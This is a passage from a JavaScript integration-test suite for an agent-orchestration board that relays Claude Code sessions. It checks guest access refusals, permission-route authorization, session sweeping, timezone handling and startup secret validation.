    eq((await takeOf('solo'))?.state, 'asked', 'the board remembers the seat as a take its host has');
    await post(B, '/api/host/events', { host_id: 'op_seat~mac', events: [{ type: 'error', channel: 'open-floor', agent: 'solo', code: 'seat_refused', message: 'refused: /s/solo does not exist', taking: { channel: 'open-floor', agent: 'solo' } }] }, { 'x-orchestratinator-key': KEY, ...sign(casey()) });
    const said = await takeOf('solo');
    eq([said?.state, said?.error, said?.code], ['refused', 'refused: /s/solo does not exist', 'seat_refused'], 'and the guest reads its host\'s refusal there, in the host\'s words');
    // Another guest in the building reads none of it (QA's I1 on K2): the
    // take names the path and the host's words, and the host is not its own.
    const other = await json(await fetch(`${B}/api/floor/take?host_id=op_seat~mac&channel=open-floor&agent=solo`, { headers: hdr(guest()) }));
    eq([other.status, other.body?.code, other.body?.take], [403, 'relay_host_id', undefined], 'another guest is refused the take on a guest\'s host', other.body);
    // The host id in the query, its own in a body (QA's F1): the route reads
    // the query, so the body is no way past.
    const decoy = await getWithBody(`${B}/api/floor/take?host_id=op_seat~mac&channel=open-floor&agent=solo`, hdr(guest()), { host_id: 'op_g~mac' });
    eq([decoy.status, decoy.body?.code, decoy.body?.take], [403, 'relay_host_id', undefined], 'nor with its own host named in a body beside the query', decoy.body);
    const byOwner = await json(await fetch(`${B}/api/floor/take?host_id=op_seat~mac&channel=open-floor&agent=solo`, { headers: hdr(owner()) }));
    eq([byOwner.status, byOwner.body?.take?.state], [200, 'refused'], 'and the owner, relayed, still reads it', byOwner.body);
    // The seat the take drew under a name new to the floor goes with the
    // refusal, as a take's does (core-pi on K2): no desk no host will run.
    const left = (await json(await fetch(`${B}/api/floor`))).body?.channels?.find((c) => c.channel === 'open-floor')?.desks?.map((d) => d.agent) ?? [];
    eq(left.includes('solo'), false, 'and the seat it drew is not left on the floor', left);
    // odev on open-floor is the owner's (the section on whose a desk is).
    const t = await take({ host_id: 'op_seat~mac', path: '/s/odev', channel: 'open-floor', agent: 'odev', seat: true }, casey());
    eq([t.status, t.body?.agent], [200, 'odev-2'], 'a name the owner holds there is numbered');
    await work('op_seat~mac', casey());
    // A desk of the owner's that is offline reads free to take, and is still
    // the owner's: the guest's host would be refused it at registration.
    await hostReg('h-asleep', [], undefined);
    await post(B, '/api/host/register', { host_id: 'h-asleep', name: 'h-asleep', protocol, desks: [{ channel: 'open-floor', agent: 'sleepy', cwd: '/o/sleepy' }] }, { 'x-orchestratinator-key': KEY });
    await post(B, '/api/host/unregister', { host_id: 'h-asleep' }, { 'x-orchestratinator-key': KEY });
    await hostReg('op_seat~mac', [bound('/s/sleepy', 'sleepy'), bound('/s/solo', 'solo')], casey());
    const z = await take({ host_id: 'op_seat~mac', path: '/s/sleepy', channel: 'open-floor', agent: 'sleepy', seat: true }, casey());
    eq([z.status, z.body?.agent], [200, 'sleepy-2'], 'and so is the name of an offline desk of the owner\'s');
    await work('op_seat~mac', casey());
    const log = JSON.stringify(await (await fetch(`${B}/api/activity?limit=60&channel=open-floor`)).json());
    assert(log.includes('which it has on another instance') && !log.includes('my-floor'), 'and the guest\'s own floor\'s name is not written on this board');
    const rel = await take({ host_id: 'op_seat~mac', path: '/s/solo', channel: 'open-floor', agent: 'solo' }, casey());
    eq([rel.status, rel.body?.code], [409, 'other_board'], 'without a seat, a release still has to be asked for by name');
  }

  console.log('\nG3: a floor the board has by that name is not looked for among all of them');
  {
    const { openDb, makeStore } = await import('../src/db.js');
    const path = `./data/service-case-${process.pid}.db`;
    for (const ext of ['', '-wal', '-shm']) rmSync(path + ext, { force: true });
    const db = openDb(path);
    const store = makeStore(db);
    store.touchAgent('Lab', 'a');
    store.ensurePersona('Den', 'b');
    eq([store.floorInCase('Lab'), store.floorInCase('Den'), store.floorScans()], ['Lab', 'Den', 0], 'a name the board has exactly never reaches the scan');
    eq([store.floorInCase('lab'), store.floorInCase('new'), store.floorScans()], ['Lab', 'new', 2], 'another spelling, or a new name, does');
    db.close();
    for (const ext of ['', '-wal', '-shm']) rmSync(path + ext, { force: true });
  }

  console.log('\nthe permission route\'s own check, reached with no relay scope in front (QA D4)');
  {
    const { openDb, makeStore } = await import('../src/db.js');
    const { createFloorRouter } = await import('../src/floor.js');
    const { default: express } = await import('express');
    const dbPath = `./data/service-route-${process.pid}.db`;
    const routeDb = openDb(dbPath);
    const store = makeStore(routeDb);
    const pass = (_q, _s, next) => next();
    const app = express();
    app.use(express.json());
    app.use((req, _res, next) => { const r = req.get('x-test-relay'); if (r) req.relay = JSON.parse(r); next(); });
    app.use(createFloorRouter({ store, auth: { adminGuard: pass, ingestGuard: pass } }));
    const srv = await new Promise((res) => { const s = app.listen(0, '127.0.0.1', () => res(s)); });
    const at = `http://127.0.0.1:${srv.address().port}`;
    const send = (path, body, relay) => fetch(`${at}${path}`, { method: 'POST', headers: { 'content-type': 'application/json', ...(relay ? { 'x-test-relay': JSON.stringify(relay) } : {}) }, body: JSON.stringify(body) }).then(json);
    eq((await send('/api/host/register', { host_id: 'h-r', name: 'h-r', desks: [{ channel: 'rt', agent: 'ra', cwd: '/r/ra' }] })).status, 200, 'the fixture: the owner\'s host seats a desk');
    await send('/api/host/events', { host_id: 'h-r', events: [{ type: 'ask', channel: 'rt', agent: 'ra', session_id: 's-ra', request_id: 'rp-1', kind: 'permission', tool: 'Write', tool_input: { file_path: 'x' }, summary: 'Write: x', options: [{ n: 1, text: 'Yes' }, { n: 3, text: 'No' }] }] });
    const g = await send('/api/floor/permission', { channel: 'rt', agent: 'ra', request_id: 'rp-1', decision: 'allow' }, { role: 'guest', op: 'op_g', name: 'Gail', buildings: [] });
    eq([g.status, g.body?.code], [403, 'desk_not_yours'], 'a guest\'s allow on the owner\'s permission, past the scope: refused by the route itself');
    const o = await send('/api/floor/permission', { channel: 'rt', agent: 'ra', request_id: 'rp-1', decision: 'allow' });
    eq(o.status, 200, 'the owner\'s allow on the same prompt is taken');
    await new Promise((res) => srv.close(res));
    routeDb.close(); // Windows deletes no file that is still open (EPERM)
    for (const ext of ['', '-wal', '-shm']) rmSync(`${dbPath}${ext}`, { force: true });
  }

  // 0.18.5 (costmo's ruling "Guest tools drop every ~15 min"): a relayed
  // desk holds no GET stream, so the idle sweep closed its MCP session at
  // SESSION_TTL_MINUTES, and the board then asked its host to reconnect it.
  // Kept while its host says its Claude Code runs (relayKept); swept as
  // before once it does not. A board of its own, with a 1.2 s TTL and a
  // 300 ms sweep, so the row waits seconds.
  console.log('\nrelay: an idle relayed session is kept while its Claude Code runs (0.18.5)');
  {
    const P3 = PORT + 3;
    const db3 = `./data/service-sweep-${process.pid}.db`;
    const sw = start(P3, db3, { ORCH_RELAY_SECRET: SECRET, SESSION_TTL_MINUTES: '0.02', ORCH_SESSION_SWEEP_MS: '300' });
    try {
      assert(await up(P3), 'the fixture: a board with a 1.2 s session TTL');
      const C = `http://127.0.0.1:${P3}`;
      // `local`: a connection made on the board's own machine, not through
      // the relay (QA's #91 I4: every session read as relayed went unseen).
      const hdr = (agent, sid, local = false) => ({ 'content-type': 'application/json', accept: 'application/json, text/event-stream', ...(local ? {} : sign(owner())), 'x-orchestratinator-key': KEY, 'x-channel': 'sweep', 'x-agent': agent, ...(sid ? { 'mcp-session-id': sid } : {}) });
      const open = async (agent, local = false) => {
        const r = await fetch(`${C}/mcp`, { method: 'POST', headers: hdr(agent, null, local), body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } }) });
        const sid = r.headers.get('mcp-session-id'); await r.text();
        await (await fetch(`${C}/mcp`, { method: 'POST', headers: hdr(agent, sid, local), body: JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' }) })).text();
        return sid;
      };
      const call = async (agent, sid, local = false) => (await fetch(`${C}/mcp`, { method: 'POST', headers: hdr(agent, sid, local), body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'whoami', arguments: {} } }) })).status;
      const reg = (desks) => fetch(`${C}/api/host/register`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY }, body: JSON.stringify({ host_id: 'h-sweep', name: 'h-sweep', protocol: JSON.parse(readFileSync('package.json', 'utf8')).protocol, desks }) });
      const running = { channel: 'sweep', agent: 'runs', cwd: '/s/runs', window: 'proc:4242' };
      const stopped = { channel: 'sweep', agent: 'stopped', cwd: '/s/stopped' };
      // 0.19.8, G6 (QA's #91 L1): a desk whose Claude Code runs, with a
      // relayed connection that never finished its handshake (no
      // `notifications/initialized`), a stuck half-open one.
      const half = { channel: 'sweep', agent: 'half', cwd: '/s/half', window: 'proc:4243' };
      // 0.19.11 (QA's #91 I4): a desk whose Claude Code runs, connected on
      // the board's own machine. Its connection holds no stream here, so it
      // is idle, and the exemption is for relayed connections only.
      const local = { channel: 'sweep', agent: 'local', cwd: '/s/local', window: 'proc:4244' };
      eq((await reg([running, stopped, half, local])).status, 200, 'the fixture: a host says one desk\'s Claude Code runs and the other\'s does not');
      const sRuns = await open('runs');
      const sStopped = await open('stopped');
      const hi = await fetch(`${C}/mcp`, { method: 'POST', headers: hdr('half'), body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } }) });
      const sHalf = hi.headers.get('mcp-session-id'); await hi.text();
      const sLocal = await open('local', true);
      eq([!!sRuns, !!sStopped, !!sHalf, !!sLocal], [true, true, true, true], 'the fixture: each desk opens a session through the relay, and one on the board\'s own machine');
      // Past the TTL and several sweeps, the host heard from all the while.
      for (let i = 0; i < 6; i++) { await sleep(500); await reg([running, stopped, half, local]); }
      eq(await call('runs', sRuns), 200, 'idle past the TTL, the relayed session of a desk whose Claude Code runs is kept: its next call is answered');
      eq(await call('stopped', sStopped), 404, 'and one whose desk runs no Claude Code is swept, as before');
      eq(await call('half', sHalf), 404, 'and a relayed session that never finished its handshake is swept, though its desk\'s Claude Code runs');
      eq(await call('local', sLocal, true), 404, 'and an idle session made on the board\'s own machine is swept, though its desk\'s Claude Code runs: only a relayed one is kept');
      // Its Claude Code ends: the exemption ends with it.
      eq((await reg([{ ...running, window: null }, stopped])).status, 200, 'the fixture: the host says the first one\'s Claude Code has ended');
      await sleep(2500);
      eq(await call('runs', sRuns), 404, 'and its idle session is swept then');
    } finally {
      sw.proc.kill();
      await sleep(200);
      for (const ext of ['', '-wal', '-shm']) rmSync(`${db3}${ext}`, { force: true });
    }
  }

  // QA, #91 M-1: host_seen is SQLite's datetime('now') (UTC, no zone).
  // relayKept read it as local time, so in Berlin a fresh host's session
  // was swept and in PST a silent host's was kept ~8 h. A host that goes
  // silent ends the exemption at HOST_STALE_SECONDS, in any zone; the suite
  // is run under TZ=Europe/Berlin and TZ=UTC beside the local one.
  console.log(`\nrelay: a host that goes silent ends the kept session (TZ=${process.env.TZ ?? Intl.DateTimeFormat().resolvedOptions().timeZone})`);
  {
    const { relayKept, HOST_STALE_SECONDS } = await import('../src/floor.js');
    const seenAt = Date.UTC(2026, 11, 11, 17, 0, 0);
    const sqlite = new Date(seenAt).toISOString().replace('T', ' ').slice(0, 19);
    const desk = { channel: 'sweep', agent: 'runs', window_id: 'proc:4242', host_seen: sqlite };
    eq(relayKept([desk], seenAt + 5_000).size, 1,
      'a host heard from 5 s ago keeps its running desk\'s relayed session');
    eq(relayKept([desk], seenAt + (HOST_STALE_SECONDS + 5) * 1000).size, 0,
      'and once it has been silent past HOST_STALE_SECONDS, the session is no longer kept');
    // QA's #91 I5: a host the board refused (protocolRefusal) is heard from
    // but runs nothing the board would reach, so its desks keep nothing.
    eq([relayKept([{ ...desk, host_refused: 1 }], seenAt + 5_000).size, relayKept([{ ...desk, outside_pid: 77 }], seenAt + 5_000).size, relayKept([{ ...desk, state: 'offline' }], seenAt + 5_000).size, relayKept([{ ...desk, window_id: null }], seenAt + 5_000).size],
      [0, 0, 0, 0], 'nor is one whose host the board refused, one held by an editor, an offline one, or one with no Claude Code running, however fresh its host');
  }

  console.log('\nrelay: a short secret fails the start');
  {
    const short = start(PORT + 2, `./data/service-short-${process.pid}.db`, { ORCH_RELAY_SECRET: 'x'.repeat(42) });
    const code = await new Promise((res) => { short.proc.on('exit', res); setTimeout(() => res('still running'), 8000); });
    if (code === 'still running') short.proc.kill('SIGKILL');
    assert(code !== 'still running' && code !== 0, `a 42-character secret ends the board at start (exit ${code})`);
    assert(/ORCH_RELAY_SECRET is set but 42 characters long/.test(short.out.text) && !short.out.text.includes('x'.repeat(42)), 'and says why, without printing it');
    for (const ext of ['', '-wal', '-shm']) rmSync(`./data/service-short-${process.pid}.db${ext}`, { force: true });
  }
} finally {
  plain.proc.kill();
  relayed.proc.kill();
  await sleep(300);
  rmDb();
}

console.log(failures ? `\nFAIL ❌ — ${failures} failure(s)` : '\nPASS ✅ — 0 failure(s)');
process.exit(failures ? 1 : 0);
